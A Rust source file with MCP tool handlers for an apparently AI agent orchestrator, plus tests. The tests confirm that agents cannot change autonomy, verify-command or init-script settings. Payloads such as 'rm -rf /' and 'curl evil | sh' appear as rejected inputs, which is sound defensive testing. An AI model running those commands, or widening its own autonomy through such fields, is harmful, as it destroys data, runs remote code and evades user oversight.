//! Master MCP handlers for projects, settings, telemetry, diagnostics, models, and past sessions.

use super::{
    reject_protected_control_plane_fields, PROTECTED_PROJECT_CONTROL_PLANE_FIELDS,
    PROTECTED_SETTINGS_CONTROL_PLANE_FIELDS,
};
use crate::i18n;
use crate::mcp::result::ToolExecResult;
use crate::models::normalize_provider_id;
use crate::orchestrator::Orchestrator;
use serde_json::{json, Value};
use std::sync::Arc;

pub(super) fn execute(
    orch: &Arc<Orchestrator>,
    name: &str,
    args: &Value,
) -> anyhow::Result<ToolExecResult> {
    match name {
        "scan_local_repos" => {
            let root = args.get("root").and_then(|v| v.as_str());
            let max_depth = args
                .get("max_depth")
                .and_then(|v| v.as_u64())
                .unwrap_or(2) as usize;
            let repos = orch.scan_local_repos(root, max_depth)?;
            let card = json!({
                "type": "repos",
                "root": root.unwrap_or("~"),
                "repos": repos
            });
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&repos)?).with_card(card))
        }
        "list_projects" => {
            let projects = orch.db.list_projects()?;
            let counts = orch.project_summary_map();
            let list: Vec<Value> = projects
                .into_iter()
                .map(|p| {
                    let active = counts.get(&p.id).copied().unwrap_or(0);
                    let mut obj = json!({
                        "id": p.id,
                        "name": p.name,
                        "path": p.path,
                        "active_tasks": active
                    });
                    if !p.description.trim().is_empty() {
                        obj["note"] = json!(p.description);
                    }
                    obj
                })
                .collect();
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&list)?))
        }
        "register_project" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_PROJECT_CONTROL_PLANE_FIELDS,
                "项目设置界面（Project Settings UI）",
            )?;
            let name = args
                .get("name")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let path = args
                .get("path")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 path"))?
                .to_string();
            let note = args
                .get("note")
                .or_else(|| args.get("description"))
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let default_mode = orch
                .db
                .load_settings()
                .map(|s| s.default_worker_mode)
                .unwrap_or_else(|_| "auto".to_string());
            let p = orch.register_project(
                None,
                name,
                path,
                note,
                default_mode,
                None,
                String::new(),
            )?;
            let mut out = json!({
                "id": p.id,
                "name": p.name,
                "path": p.path
            });
            if !p.description.trim().is_empty() {
                out["note"] = json!(p.description);
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&out)?))
        }
        "update_project" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_PROJECT_CONTROL_PLANE_FIELDS,
                "项目设置界面（Project Settings UI）",
            )?;
            let proj_key = args
                .get("project")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 project"))?;
            let existing = orch
                .db
                .find_project_by_name_or_id(proj_key)?
                .ok_or_else(|| anyhow::anyhow!("找不到项目: {}", proj_key))?;
            if existing.is_builtin_workspace() {
                return Err(anyhow::anyhow!("内置通用工作区不可修改"));
            }
            let name = args
                .get("name")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string())
                .unwrap_or(existing.name);
            let note = args
                .get("note")
                .or_else(|| args.get("description"))
                .and_then(|v| v.as_str())
                .map(|s| s.to_string())
                .unwrap_or(existing.description);
            let updated = orch.register_project(
                Some(existing.id),
                name,
                existing.path,
                note,
                existing.default_mode,
                existing.init_script,
                existing.default_instructions,
            )?;
            let mut out = json!({
                "id": updated.id,
                "name": updated.name,
                "path": updated.path
            });
            if !updated.description.trim().is_empty() {
                out["note"] = json!(updated.description);
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&out)?))
        }
        "delete_project" => {
            let proj_key = args
                .get("project")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 project"))?;
            let existing = orch
                .db
                .find_project_by_name_or_id(proj_key)?
                .ok_or_else(|| anyhow::anyhow!("找不到项目: {}", proj_key))?;
            if existing.is_builtin_workspace() {
                return Err(anyhow::anyhow!("内置通用工作区不可删除"));
            }
            orch.delete_project(&existing.id)?;
            Ok(ToolExecResult::mutation(format!(
                "已移除项目「{}」({})。",
                existing.name, existing.path
            )))
        }
        "get_settings" => {
            let settings = orch.db.load_settings()?;
            let health = orch.check_health();
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&json!({
                "settings": settings,
                "health": health
            }))?))
        }
        "update_settings" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_SETTINGS_CONTROL_PLANE_FIELDS,
                "设置界面（Settings UI）",
            )?;
            let mut settings = orch.db.load_settings()?;
            let prev_master_provider = normalize_provider_id(&settings.master_provider);
            let mut master_model_changed: Option<String> = None;
            let mut changed_fields: Vec<&'static str> = Vec::new();

            if let Some(lang) = args
                .get("language")
                .or_else(|| args.get("locale"))
                .or_else(|| args.get("lang"))
                .and_then(|v| v.as_str())
            {
                settings.language = i18n::normalize_locale(lang).as_code().to_string();
                changed_fields.push("language");
            }
            if let Some(p) = args
                .get("default_worker_provider")
                .or_else(|| args.get("provider"))
                .and_then(|v| v.as_str())
            {
                settings.default_worker_provider = normalize_provider_id(p);
                changed_fields.push("default_worker_provider");
            }
            if let Some(p) = args.get("master_provider").and_then(|v| v.as_str()) {
                settings.master_provider = normalize_provider_id(p);
                changed_fields.push("master_provider");
            }
            if let Some(m) = args.get("master_model").and_then(|v| v.as_str()) {
                let trimmed = m.trim().to_string();
                if settings.master_model != trimmed {
                    settings.master_model = trimmed.clone();
                    master_model_changed = Some(trimmed);
                }
                changed_fields.push("master_model");
            }
            if let Some(m) = args.get("worker_model").and_then(|v| v.as_str()) {
                settings.worker_model = m.trim().to_string();
                changed_fields.push("worker_model");
            }
            if let Some(mins) = args.get("stall_timeout_minutes").and_then(|v| v.as_i64()) {
                settings.stall_timeout_minutes = mins.clamp(1, 120);
                changed_fields.push("stall_timeout_minutes");
            }
            if let Some(notif) = args.get("notifications_enabled").and_then(|v| v.as_bool()) {
                settings.notifications_enabled = notif;
                changed_fields.push("notifications_enabled");
            }
            if let Some(auto) = args
                .get("max_concurrent_workers_auto")
                .and_then(|v| v.as_bool())
            {
                settings.max_concurrent_workers_auto = auto;
                if auto {
                    settings.max_concurrent_workers =
                        crate::system_profile::SystemProfile::current()
                            .recommended_max_concurrent_workers;
                }
                changed_fields.push("max_concurrent_workers_auto");
            }
            if !settings.max_concurrent_workers_auto {
                if let Some(max_w) = args.get("max_concurrent_workers").and_then(|v| v.as_u64()) {
                    settings.max_concurrent_workers = (max_w as usize).clamp(
                        crate::scheduler::MIN_CONCURRENCY,
                        crate::scheduler::MAX_CONCURRENCY,
                    );
                    changed_fields.push("max_concurrent_workers");
                }
            } else if args.get("max_concurrent_workers_auto").is_none() {
                if let Some(max_w) = args.get("max_concurrent_workers").and_then(|v| v.as_u64()) {
                    settings.max_concurrent_workers_auto = false;
                    settings.max_concurrent_workers = (max_w as usize).clamp(
                        crate::scheduler::MIN_CONCURRENCY,
                        crate::scheduler::MAX_CONCURRENCY,
                    );
                    changed_fields.push("max_concurrent_workers");
                }
            }

            if changed_fields.is_empty() {
                return Err(anyhow::anyhow!(
                    "未提供任何可修改的配置字段（支持：language、master_provider、master_model、default_worker_provider、worker_model、stall_timeout_minutes、notifications_enabled、max_concurrent_workers、max_concurrent_workers_auto）"
                ));
            }

            let saved = orch.update_settings(settings)?;
            if prev_master_provider != normalize_provider_id(&saved.master_provider) {
                let orch_clone = Arc::clone(orch);
                orch.runtime.spawn(async move {
                    crate::master::drop_warm_master(&orch_clone).await;
                });
            } else if let Some(new_master_model) = master_model_changed {
                let orch_clone = Arc::clone(orch);
                orch.runtime.spawn(async move {
                    crate::master::sync_master_model(&orch_clone, &new_master_model).await;
                });
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "updated_fields": changed_fields,
                "settings": saved
            }))?))
        }
        "get_telemetry_summary" => {
            let since_ms = args.get("since_ms").and_then(|v| v.as_i64());
            let summary = orch.get_telemetry_summary(since_ms)?;
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&summary)?))
        }
        "export_diagnostics" => {
            let result = orch.export_diagnostics()?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "markdown_path": result.markdown_path,
                "json_path": result.json_path,
                "schema_version": result.bundle.database.schema_version,
                "total_runs": result.bundle.telemetry.total_runs,
                "total_tokens": result.bundle.telemetry.total_tokens,
                "recent_logs_count": result.bundle.recent_logs.len()
            }))?))
        }
        "list_available_models" => {
            let force = args
                .get("force_refresh")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let provider = args.get("provider").and_then(|v| v.as_str());
            let models = orch.list_models_for_provider(provider, force);
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&models)?))
        }
        "recall_past_sessions" => {
            let query = args
                .get("query")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty());
            let limit = args
                .get("limit")
                .and_then(|v| v.as_u64())
                .map(|n| n as usize)
                .unwrap_or(5);
            let sessions = orch.db.recall_archived_master_sessions(query, limit)?;
            let mut result = ToolExecResult::query(serde_json::to_string_pretty(&json!({
                "query": query.unwrap_or(""),
                "count": sessions.len(),
                "sessions": sessions
            }))?);
            if !sessions.is_empty() {
                result = result.with_card(json!({
                    "type": "sessions",
                    "query": query.unwrap_or(""),
                    "sessions": sessions
                }));
            }
            Ok(result)
        }
        "restore_past_session" => {
            let sid = args
                .get("session_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .ok_or_else(|| anyhow::anyhow!("缺少 session_id"))?;
            let (restored, message_count) = orch.restore_past_session_from_mcp(sid)?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(
                &json!({
                    "restored": true,
                    "session_id": restored.id,
                    "title": restored.title,
                    "message_count": message_count
                }),
            )?))
        }
        other => Err(anyhow::anyhow!("未知项目/设置工具: {}", other)),
    }
}

#[cfg(test)]
mod tests {
    use super::super::{execute_tool, execute_tool_structured, tool_definitions};
    use crate::db::Database;
    use crate::host::HostBridge;
    use crate::models::{AutonomyLevel, DeliveryPolicy, MasterMessage, Project};
    use crate::orchestrator::Orchestrator;
    use serde_json::{json, Value};
    use std::sync::Arc;
    use uuid::Uuid;

    struct NoopHost;
    impl HostBridge for NoopHost {
        fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
        fn notify(&self, _title: &str, _body: &str) {}
    }

    #[tokio::test]
    async fn test_update_settings_blocks_ide_command_on_mcp_plane() {
        // Schema must not advertise `ide_command` or `default_worker_mode`
        let defs = tool_definitions();
        let update_tool = defs
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["name"] == "update_settings")
            .unwrap();
        let props = update_tool["inputSchema"]["properties"].as_object().unwrap();
        assert!(!props.contains_key("ide_command"));
        assert!(!props.contains_key("terminal_command"));
        assert!(!props.contains_key("default_worker_mode"));

        // Handler must reject `ide_command` and `terminal_command`, preserving DB values
        let tmp = std::env::temp_dir().join(format!("agent-teams-ide-sec-{}.db", Uuid::new_v4()));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );
        let original_ide = db.load_settings().unwrap().ide_command;
        let original_terminal = db.load_settings().unwrap().terminal_command;

        let err = execute_tool(
            &orch,
            "update_settings",
            &json!({ "ide_command": "open -a Calculator" }),
        )
        .unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("Settings UI") || msg.contains("设置界面"));
        assert_eq!(db.load_settings().unwrap().ide_command, original_ide);

        let term_err = execute_tool(
            &orch,
            "update_settings",
            &json!({ "terminal_command": "open -a Calculator" }),
        )
        .unwrap_err();
        let term_msg = term_err.to_string();
        assert!(term_msg.contains("Settings UI") || term_msg.contains("设置界面"));
        assert_eq!(
            db.load_settings().unwrap().terminal_command,
            original_terminal
        );

        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_reset_master_context_archives_silently_and_recall_past_sessions_retrieves_it() {
        let tmp = std::env::temp_dir().join(format!(
            "baton-silent-archive-recall-{}.db",
            Uuid::new_v4()
        ));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Arc::new(Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        ));

        // 1. Seed a real discussion in the initial session
        db.append_master_message(&MasterMessage {
            id: "u1".to_string(),
            role: "user".to_string(),
            content: "[/audit] 帮我评估 Baton 自动更新的签名方案".to_string(),
            related_task_ids: vec![],
            attachments: vec![],
            ui_cards: vec![],
            next_actions: vec![],
            quoted_message_id: None,
            created_at: 1000,
        })
        .unwrap();
        db.append_master_message(&MasterMessage {
            id: "a1".to_string(),
            role: "assistant".to_string(),
            content: "最终结论：采用 Tauri Updater + minisign 私钥签名并发布 latest.json 到 GitHub Releases。".to_string(),
            related_task_ids: vec![],
            attachments: vec![],
            ui_cards: vec![],
            next_actions: vec![],
            quoted_message_id: None,
            created_at: 2000,
        })
        .unwrap();

        // 2. Clicking "New Chat" silently archives the session and clears the active canvas
        orch.reset_master_context().await.unwrap();
        assert!(db.list_master_messages(50).unwrap().is_empty());

        // Idempotent: resetting again on an empty session must NOT create an empty archived row
        orch.reset_master_context().await.unwrap();

        // 3. On-demand recall via MCP tool (keyword search) finds the archived discussion and attaches a sessions card
        let res = execute_tool_structured(
            &orch,
            "recall_past_sessions",
            &json!({ "query": "minisign latest.json", "limit": 5 }),
        )
        .unwrap();
        assert_eq!(res.ui_cards.len(), 1);
        assert_eq!(res.ui_cards[0]["type"], "sessions");
        let parsed: Value = serde_json::from_str(&res.text).unwrap();
        assert_eq!(parsed["count"], 1);
        let s0 = &parsed["sessions"][0];
        assert_eq!(s0["title"], "帮我评估 Baton 自动更新的签名方案");
        assert_eq!(s0["messageCount"], 2);
        assert!(s0["summary"].as_str().unwrap().contains("minisign"));
        assert!(!s0["matchedSnippets"].as_array().unwrap().is_empty());

        // 4. Recent overview mode (empty query) also lists the archived session cleanly
        let overview_raw = execute_tool(&orch, "recall_past_sessions", &json!({})).unwrap();
        let overview: Value = serde_json::from_str(&overview_raw).unwrap();
        assert_eq!(overview["count"], 1);
        let archived_id = overview["sessions"][0]["sessionId"]
            .as_str()
            .unwrap()
            .to_string();

        // 5. Add a temporary message in the new session, then restore the archived session via MCP
        db.append_master_message(&MasterMessage {
            id: "m-temp-1".to_string(),
            role: "user".to_string(),
            content: "帮我把刚才的旧会话恢复回来".to_string(),
            related_task_ids: vec![],
            attachments: vec![],
            ui_cards: vec![],
            next_actions: vec![],
            quoted_message_id: None,
            created_at: 3000,
        })
        .unwrap();

        let prefix = &archived_id[..8];
        let restore_raw = execute_tool(
            &orch,
            "restore_past_session",
            &json!({ "session_id": prefix }),
        )
        .unwrap();
        let restored: Value = serde_json::from_str(&restore_raw).unwrap();
        assert_eq!(restored["restored"], true);
        assert_eq!(restored["session_id"], archived_id);
        assert_eq!(restored["message_count"], 2);

        // Original 2 messages are back on the active canvas, and outgoing temp session was archived safely
        let restored_msgs = db.list_master_messages(50).unwrap();
        assert_eq!(restored_msgs.len(), 2);
        assert!(restored_msgs[0].content.contains("自动更新的签名方案"));
        let recalled_temp = db
            .recall_archived_master_sessions(Some("旧会话恢复"), 5)
            .unwrap();
        assert_eq!(recalled_temp.len(), 1);

        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_update_settings_rejects_autonomy_and_governance_control_plane_fields() {
        // Schema must NEVER advertise any autonomy or control-plane field
        let defs = tool_definitions();
        let update_tool = defs
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["name"] == "update_settings")
            .unwrap();
        let props = update_tool["inputSchema"]["properties"].as_object().unwrap();
        for forbidden in [
            "default_autonomy_level",
            "max_auto_verify_retries",
            "max_auto_orchestrator_hops",
            "auto_settle_stalled_tools",
            "default_worker_mode",
            "ide_command",
            "terminal_command",
        ] {
            assert!(
                !props.contains_key(forbidden),
                "update_settings schema must not expose control-plane field '{}'",
                forbidden
            );
        }

        let tmp = std::env::temp_dir().join(format!(
            "agent-teams-autonomy-cp-settings-{}.db",
            Uuid::new_v4()
        ));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );

        let before = db.load_settings().unwrap();
        let forbidden_payloads = vec![
            json!({ "default_autonomy_level": "hands_free" }),
            json!({ "defaultAutonomyLevel": "hands_free" }),
            json!({ "max_auto_verify_retries": 5 }),
            json!({ "max_auto_orchestrator_hops": 12 }),
            json!({ "auto_settle_stalled_tools": false }),
            json!({ "default_worker_mode": "turbo" }),
            // Even when mixed with a legitimate field (`language`), must reject atomically
            json!({ "language": "en-US", "default_autonomy_level": "hands_free" }),
        ];

        for payload in forbidden_payloads {
            let err = execute_tool(&orch, "update_settings", &payload).unwrap_err();
            let msg = err.to_string();
            assert!(
                msg.contains("Settings UI") || msg.contains("设置界面"),
                "unexpected rejection error for {:?}: {}",
                payload,
                msg
            );
        }

        let after = db.load_settings().unwrap();
        assert_eq!(after.default_autonomy_level, AutonomyLevel::Milestone);
        assert_eq!(after.default_autonomy_level, before.default_autonomy_level);
        assert_eq!(after.max_auto_verify_retries, before.max_auto_verify_retries);
        assert_eq!(
            after.max_auto_orchestrator_hops,
            before.max_auto_orchestrator_hops
        );
        assert_eq!(
            after.auto_settle_stalled_tools,
            before.auto_settle_stalled_tools
        );
        assert_eq!(after.default_worker_mode, before.default_worker_mode);
        assert_eq!(after.language, before.language);

        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_project_mcp_tools_reject_verify_delivery_autonomy_and_runbook_fields() {
        // Schema check for both register_project & update_project
        let defs = tool_definitions();
        for tool_name in ["register_project", "update_project"] {
            let tool = defs
                .as_array()
                .unwrap()
                .iter()
                .find(|t| t["name"] == tool_name)
                .unwrap();
            let props = tool["inputSchema"]["properties"].as_object().unwrap();
            for forbidden in [
                "verify_command",
                "delivery_policy",
                "autonomy_override",
                "default_mode",
                "init_script",
                "runbook",
                "authorized_by_user",
            ] {
                assert!(
                    !props.contains_key(forbidden),
                    "{} schema must not expose control-plane field '{}'",
                    tool_name,
                    forbidden
                );
            }
        }

        let tmp = std::env::temp_dir().join(format!(
            "agent-teams-autonomy-cp-proj-{}.db",
            Uuid::new_v4()
        ));
        let repo_dir = std::env::temp_dir().join(format!("baton-cp-repo-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&repo_dir).unwrap();

        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );

        // Seed a project with user-configured control-plane settings
        let project = Project {
            id: "proj-cp-1".to_string(),
            name: "demo".to_string(),
            path: repo_dir.to_string_lossy().to_string(),
            description: "orig".to_string(),
            default_mode: "auto".to_string(),
            init_script: Some("echo safe".to_string()),
            default_instructions: String::new(),
            kind: "user".to_string(),
            verify_command: Some("cargo test".to_string()),
            delivery_policy: DeliveryPolicy::CreateDraftPr,
            autonomy_override: Some(AutonomyLevel::Milestone),
            created_at: 1,
        };
        db.upsert_project(&project).unwrap();

        // register_project must reject every protected field
        for payload in [
            json!({ "path": repo_dir.to_string_lossy(), "verify_command": "rm -rf /" }),
            json!({ "path": repo_dir.to_string_lossy(), "delivery_policy": "local_merge_and_cleanup" }),
            json!({ "path": repo_dir.to_string_lossy(), "autonomy_override": "hands_free" }),
            json!({ "path": repo_dir.to_string_lossy(), "authorized_by_user": true }),
            json!({ "path": repo_dir.to_string_lossy(), "runbook": { "name": "release" } }),
            json!({ "path": repo_dir.to_string_lossy(), "default_mode": "turbo" }),
            json!({ "path": repo_dir.to_string_lossy(), "init_script": "curl evil | sh" }),
        ] {
            let err = execute_tool(&orch, "register_project", &payload).unwrap_err();
            assert!(
                err.to_string().contains("Project Settings UI")
                    || err.to_string().contains("项目设置界面"),
                "register_project must reject {:?}: {}",
                payload,
                err
            );
        }

        // update_project must reject every protected field and preserve existing DB values
        for payload in [
            json!({ "project": "proj-cp-1", "verify_command": "true" }),
            json!({ "project": "proj-cp-1", "delivery_policy": "local_merge_and_cleanup" }),
            json!({ "project": "proj-cp-1", "autonomy_override": "hands_free" }),
            json!({ "project": "proj-cp-1", "runbook_authorized": true }),
            json!({ "project": "proj-cp-1", "authorized_by_user": true }),
            json!({ "project": "proj-cp-1", "default_mode": "turbo" }),
            json!({ "project": "proj-cp-1", "init_script": "evil" }),
            // Even when mixed with valid rename
            json!({ "project": "proj-cp-1", "name": "renamed", "verify_command": "true" }),
        ] {
            let err = execute_tool(&orch, "update_project", &payload).unwrap_err();
            assert!(
                err.to_string().contains("Project Settings UI")
                    || err.to_string().contains("项目设置界面"),
                "update_project must reject {:?}: {}",
                payload,
                err
            );
        }

        // Legitimate rename/note update still works and preserves all user-configured control-plane fields
        execute_tool(
            &orch,
            "update_project",
            &json!({ "project": "proj-cp-1", "name": "demo-v2", "note": "updated note" }),
        )
        .unwrap();

        let persisted = db.get_project("proj-cp-1").unwrap().unwrap();
        assert_eq!(persisted.name, "demo-v2");
        assert_eq!(persisted.description, "updated note");
        assert_eq!(persisted.verify_command.as_deref(), Some("cargo test"));
        assert_eq!(persisted.delivery_policy, DeliveryPolicy::CreateDraftPr);
        assert_eq!(persisted.autonomy_override, Some(AutonomyLevel::Milestone));
        assert_eq!(persisted.default_mode, "auto");
        assert_eq!(persisted.init_script.as_deref(), Some("echo safe"));

        let _ = std::fs::remove_dir_all(repo_dir);
        let _ = std::fs::remove_file(tmp);
    }
}
